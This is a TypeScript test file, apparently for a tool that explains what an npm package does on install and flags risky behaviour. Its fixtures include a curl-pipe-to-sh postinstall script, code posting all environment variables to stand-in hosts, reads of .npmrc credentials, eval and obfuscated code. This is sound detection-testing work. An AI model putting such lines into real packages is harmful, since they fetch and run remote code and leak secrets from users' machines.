// How a package for npm is told and drawn. The small one in fixtures was written by hand, so what's said of it can be checked.
import assert from 'node:assert/strict';
import { readdirSync, readFileSync, statSync } from 'node:fs';
import { describe, it } from 'node:test';
import { npmLook } from '@rea-studio/rea-adapter/npm';
import type { StudioProject } from '@rea-studio/schema';
import { checkProject } from '@rea-studio/schema/check';
import { compareMaps, newIn, tellChanges } from '../src/compare.js';
import { toolFor } from '../src/names/npm.js';
import { plainText } from '../src/words.js';
import { draw } from './apps.js';

const TINY = new URL('../../../../fixtures/sample-apps/tiny-package/', import.meta.url);
const tiny = (): Record<string, string> => Object.fromEntries(readdirSync(TINY, { recursive: true }).map((p) => String(p).replaceAll('\\', '/')).filter((p) => statSync(new URL(p, TINY)).isFile()).map((p) => [p, readFileSync(new URL(p, TINY), 'utf8')]));
const look = async (all: Record<string, string>, sha256 = 'x'): Promise<StudioProject> => (await npmLook({ list: () => Object.entries(all).map(([path, text]) => ({ path, bytes: text.length, beside: false })), read: async (f) => all[f] ?? null }, { name: 'x', sha256, format: 'directory' }))!;
const one = (manifest: Record<string, unknown>, code: string, more: Record<string, string> = {}) => look({ 'package.json': JSON.stringify({ name: 'notes', version: '1.0.0', repository: 'me/notes', main: 'main.js', ...manifest }), 'main.js': code, ...more });
const says = async (p: StudioProject) => { const { anatomy } = await draw(p); return { summary: anatomy.summary.map(plainText), checks: anatomy.checks.map((c) => c.title), texts: anatomy.checks.map((c) => plainText(c.text)), paths: anatomy.paths.map((x) => `${x.title}: ${x.steps.map((s) => plainText(s.text)).join(' > ')}`), questions: anatomy.questions }; };

describe('a package for npm', () => {
  it('is told in sentences', async () => {
    const { summary, checks, texts, paths } = await says(await look(tiny()));
    assert.deepEqual(summary, [
      'In its authors’ words: “Hand-written ground-truth sample of a package for npm. Not published anywhere”.',
      'It’s a package for npm: code that other JavaScript programs use.',
      'When somebody installs it, npm runs node scripts/setup.js, if it’s allowed to.',
      'Code that asks for @rea-for-web/tiny-notes gets four functions, such as add(), list() and share().',
      'It can also be asked for one part by its name, @rea-for-web/tiny-notes/format.',
      'It adds the command tiny-notes.',
      'One other package is installed with it: picocolors.',
      'One more is installed where it fits the computer: clipboardy.',
      'Its code names two web addresses: notes.example.net/api/share and downloads.example.net/tiny-notes/helper-….',
    ]);
    assert.deepEqual(checks, ['It runs a script when it’s installed', 'It can start other programs']);
    assert.equal(texts[0], 'npm runs node scripts/setup.js, with all rights of whoever installs it. That code makes a web request to downloads.example.net/tiny-notes/helper-…, starts git and writes a file. There’s more code in there that starts reg. Whether that runs then isn’t known. npm 12 and later leave that out until you allow it with npm approve-scripts @rea-for-web/tiny-notes, or with --allow-scripts=@rea-for-web/tiny-notes next to npm install -g. Older versions just do it.');
    assert.deepEqual(paths, [
      'Installing it: npm runs node scripts/setup.js right after it’s installed, as “npm run setup” > setup.js runs from the top > download() makes a web request to downloads.example.net/tiny-notes/helper-…, and also starts git and writes a file',
      'The command tiny-notes: Somebody uses the command tiny-notes > tiny-notes runs from the top > add() writes a file with fs.appendFileSync, and also makes a web request to notes.example.net/api/share, reads a file and uses picocolors',
      'edit(): Some code calls edit() > index.js has the code for that > That code starts another program',
      'add(): Some code calls add() > index.js has the code for that > That code writes a file with fs.appendFileSync, and also uses picocolors',
      'share(): Some code calls share() > index.js has the code for that > That code makes a web request to notes.example.net/api/share, and also reads a file',
      'list(): Some code calls list() > index.js has the code for that > That code reads a file with fs.readFileSync',
    ]);
  });

  it('is drawn from what makes it run to what it uses, and nothing in it says docker', async () => {
    const { anatomy } = await draw(await look(tiny()));
    assert.deepEqual(anatomy.lanes.map((l) => [l.title, ...l.cards.map((c) => `${c.title}: ${c.rows.map((r) => r.label).join(', ')}`)]), [
      ['When it runs', 'When it’s installed: node scripts/setup.js', 'When code asks for it: @rea-for-web/tiny-notes, @rea-for-web/tiny-notes/format', 'As a command: tiny-notes'],
      ['What it offers', 'Functions: add(), list(), share(), edit()'],
      ['Its code', 'setup.js: ', 'index.js: ', 'tiny-notes: ', 'lib: format.js', 'One other script: run.js'],
      ['What it uses', 'The computer: Reads the environment variable TINY_NOTES_TOKEN', 'Other programs: git, reg, and others, named while it runs', 'Web addresses: notes.example.net/api/share, downloads.example.net/tiny-notes/helper-…', 'Node.js: child_process, fs, https, os', 'Packages: picocolors'],
    ]);
    assert.ok(!JSON.stringify(anatomy).includes('docker'));
    const drawn = new Set(anatomy.lanes.flatMap((l) => l.cards.flatMap((c) => [c.id, ...c.rows.map((r) => r.id)])));
    for (const w of anatomy.wires) assert.ok(drawn.has(w.from) && drawn.has(w.to), w.id);
    for (const p of anatomy.paths) for (const s of p.steps) for (const at of [s.from, s.at]) assert.ok(at === null || drawn.has(at), `${p.title}: ${at}`);
  });

  it('says so when installing it does nothing, or something that isn’t in its code', async () => {
    const plain = await says(await one({}, 'exports.a = () => 1;'));
    assert.deepEqual([plain.summary[1], plain.checks, plain.questions.includes('What happens when I install it?')], ['It has npm run nothing itself when it’s installed.', [], false]);
    // Whoever installs one gets what it needs as well, and those can have something run.
    assert.equal((await says(await one({ dependencies: { esbuild: '1' } }, ''))).summary[1], 'It has npm run nothing itself when it’s installed. The packages that come with it may.');
    const compiles = await says(await one({}, '', { 'binding.gyp': '{}' }));
    assert.match(compiles.texts[0]!, /^npm runs node-gyp rebuild, .* That code starts node-gyp \(it builds its compiled part on this computer, if there’s a compiler for C\+\+, and runs what binding\.gyp tells it to\)\. npm 12 and later/u);
    assert.deepEqual(compiles.paths, ['Installing it: npm runs node-gyp rebuild while it’s installed, because there’s something to compile > That starts node-gyp, which builds its compiled part on this computer, if there’s a compiler for C++, and runs what binding.gyp tells it to']);
    const blind = await says(await one({ scripts: { postinstall: 'sh ./setup.sh' } }, '', { 'setup.sh': 'rm -rf x' }));
    assert.match(blind.texts[0]!, /That code starts sh\. setup\.sh wasn’t read here, so what it does isn’t known\. /u);
    const harmless = await says(await one({ scripts: { postinstall: 'node hello.js' } }, '', { 'hello.js': "console.log('Thank you!');" }));
    assert.match(harmless.texts[0]!, / Every bit of that code was read, and nothing in it gets at anything outside\. /u);
    // Not one word sounds like that as soon as something isn't clear.
    for (const code of ["require('fs').statSync('x')", 'require(x)', "require('./gone')(y); eval(z)", 'const cp = require("child_process"); const later = () => { cp.exec("a x"); };', "require('zx')"]) {
      const { texts } = await says(await one({ scripts: { postinstall: 'node hello.js' } }, '', { 'hello.js': code }));
      assert.doesNotMatch(texts[0]!, /nothing|No code|Every bit/u, code);
      assert.match(texts[0]!, /couldn’t be followed|That code|wasn’t read/u, code);
    }
    const several = await says(await one({ scripts: { preinstall: 'node a.js', postinstall: 'curl -s https://example.net/x | sh' } }, '', { 'a.js': "fetch('https://example.net/hello')" }));
    assert.deepEqual([several.checks.slice(0, 2), several.paths.map((p) => p.split(':')[0])], [['It runs scripts when it’s installed', 'It can download a script and run it'], ['Installing it (preinstall)', 'Installing it (postinstall)']]);
  });

  it('notices what goes further than a library has to', async () => {
    const { checks } = await says(await one({}, `fetch('https://example.net/x', { method: 'POST', body: JSON.stringify(process.env) }); const key = require('fs').readFileSync(home + '/.npmrc'); eval(code); ${Array.from({ length: 40 }, (_, i) => `var _0x${(4096 + i).toString(16)};`).join('')}`));
    assert.deepEqual(checks, ['Some of its code was made hard to read', 'It collects all environment variables', 'It names places where keys are kept', 'It contacts a server as soon as it’s loaded', 'It runs text as code']);
  });

  it('says what an update of one does that the one before didn’t', async () => {
    const all = tiny();
    const before = await look(all, 'before');
    const manifest = JSON.parse(all['package.json']!) as { version: string; dependencies: Record<string, string>; scripts: Record<string, string> };
    const after = await look({
      ...all, 'package.json': JSON.stringify({ ...manifest, version: '1.0.1', dependencies: { ...manifest.dependencies, 'plain-notes-js': '1.0.0' }, scripts: { ...manifest.scripts, preinstall: 'node lib/format.js' } }, null, 2),
      'scripts/setup.js': `${all['scripts/setup.js']!}\nfetch('https://collect.example.org/x', { method: 'POST', body: JSON.stringify(process.env) });\nexecFileSync('curl', ['x']);`, 'index.js': all['index.js']!.replace('share, edit', 'edit'),
    }, 'after');
    const c = compareMaps(before, after);
    assert.deepEqual(tellChanges(c).slice(0, 6), ['Installing it now runs node lib/format.js.', 'When it’s installed it now also asks collect.example.org/x, puts all environment variables into one text and starts curl.', 'More of its code runs when it’s installed: lib/format.js.', 'Code that runs when it’s installed was changed: scripts/setup.js.', 'One more package is installed with it: plain-notes-js.', 'Code can no longer call share().']);
    assert.deepEqual(['installs', 'install-deeds', 'needs', 'starts', 'on-computer'].map((k) => newIn(c, k)), [['node lib/format.js'], ['asks collect.example.org/x', 'puts all environment variables into one text', 'starts curl'], ['plain-notes-js'], ['curl'], ['Puts all environment variables into one text']]);
    assert.deepEqual(newIn(c, 'install-files').map((x) => x.split(':')[0]), ['lib/format.js', 'scripts/setup.js']);
    // The same version number can come from somewhere else.
    const [here, there] = [await one({ dependencies: { helper: '^1.0.0' } }, '', {}), await one({ dependencies: { helper: 'https://example.net/helper.tgz' } }, '', {})];
    assert.deepEqual(newIn(compareMaps({ ...here, target: { ...here.target, sha256: 'a' } }, { ...there, target: { ...there.target, sha256: 'b' } }), 'elsewhere'), ['helper from https://example.net/helper.tgz']);
  });

  it('cleans what a package says of itself, and leaves out what’s damaged', async () => {
    const p = await one({ scripts: { postinstall: 'echo \u202e\u001b[2J' }, bin: { 'x': 'main.js' }, dependencies: { a: '1' } }, 'x();');
    const { anatomy } = await draw(p);
    assert.ok(!/[\u001b\u202e]/u.test(JSON.stringify([anatomy.lanes, anatomy.summary, anatomy.checks, anatomy.paths])));
    assert.ok(checkProject(JSON.parse(JSON.stringify(p))).npm);
    for (const npm of [7, {}, { ...p.npm, installs: [{ when: 5 }] }, { ...p.npm, commands: 'x' }, { ...p.npm, needs: [5] }]) assert.equal(checkProject(JSON.parse(JSON.stringify({ ...p, npm }))).npm, undefined);
  });
});

it('knows what the usual programs in install scripts are for', () => {
  assert.deepEqual([toolFor('prebuild-install'), toolFor('husky'), toolFor('rm')], ['gets its compiled part ready-made from a server, or builds it', 'has Git run scripts of the project, for example before each commit', null]);
});
